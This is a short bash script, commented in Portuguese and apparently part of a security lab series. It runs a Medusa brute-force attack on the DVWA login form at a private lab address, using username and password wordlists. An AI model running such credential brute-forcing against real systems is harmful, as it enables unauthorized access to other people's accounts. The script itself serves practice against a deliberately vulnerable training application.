#!/bin/bash
# =============================================================
# 03 - Simulação 2: Força bruta no formulário de login do DVWA
# Uso: ./03_ataque_dvwa.sh [IP_DO_ALVO]
# Pré-requisito: executar a partir da raiz do repositório,
#                para que o caminho das wordlists seja encontrado.
# =============================================================

ALVO="${1:-192.168.56.100}"

medusa -h "$ALVO" \
  -U wordlists/usuarios.txt \
  -P wordlists/senhas.txt \
  -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' \
  -t 1
